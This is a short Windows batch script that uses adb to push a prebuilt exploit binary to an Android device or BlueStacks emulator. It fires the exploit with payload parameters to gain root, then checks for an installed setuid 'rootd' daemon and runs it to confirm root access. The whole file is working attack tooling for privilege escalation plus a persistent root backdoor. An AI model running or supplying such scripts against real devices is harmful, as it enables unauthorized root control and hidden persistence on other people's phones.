@echo off
REM One-click: push exploit to the clone and install the rootd daemon.
setlocal
set "ADB=C:\Users\Keira\Desktop\platform-tools\adb.exe"
if not exist "%ADB%" set "ADB=C:\Program Files\BlueStacks_nxt\HD-Adb.exe"
set "SERIAL=%~1"
if "%SERIAL%"=="" set "SERIAL=127.0.0.1:5595"
set "EXPLOIT=%~dp0..\out\exploit_np"
echo [*] Target: %SERIAL%
"%ADB%" connect %SERIAL% >nul 2>&1
if not exist "%EXPLOIT%" ( echo [!] %EXPLOIT% not found - build it first. & pause & exit /b 1 )
"%ADB%" -s %SERIAL% push "%EXPLOIT%" /data/local/tmp/exploit_np >nul
"%ADB%" -s %SERIAL% shell "chmod 755 /data/local/tmp/exploit_np"
echo [*] Firing exploit (retry-safe; reboot and re-run if it crashes)...
"%ADB%" -s %SERIAL% shell "PAYLOAD=1 RECVBLOCK=5000 RECVHOLDS=1 /data/local/tmp/exploit_np rchain bss 15 130"
echo.
"%ADB%" -s %SERIAL% shell "if [ -u /data/local/tmp/rootd ]; then echo [+] rootd installed:; /data/local/tmp/rootd -s -c id; else echo [!] rootd MISSING - root not achieved this run, re-run this script; fi"
pause
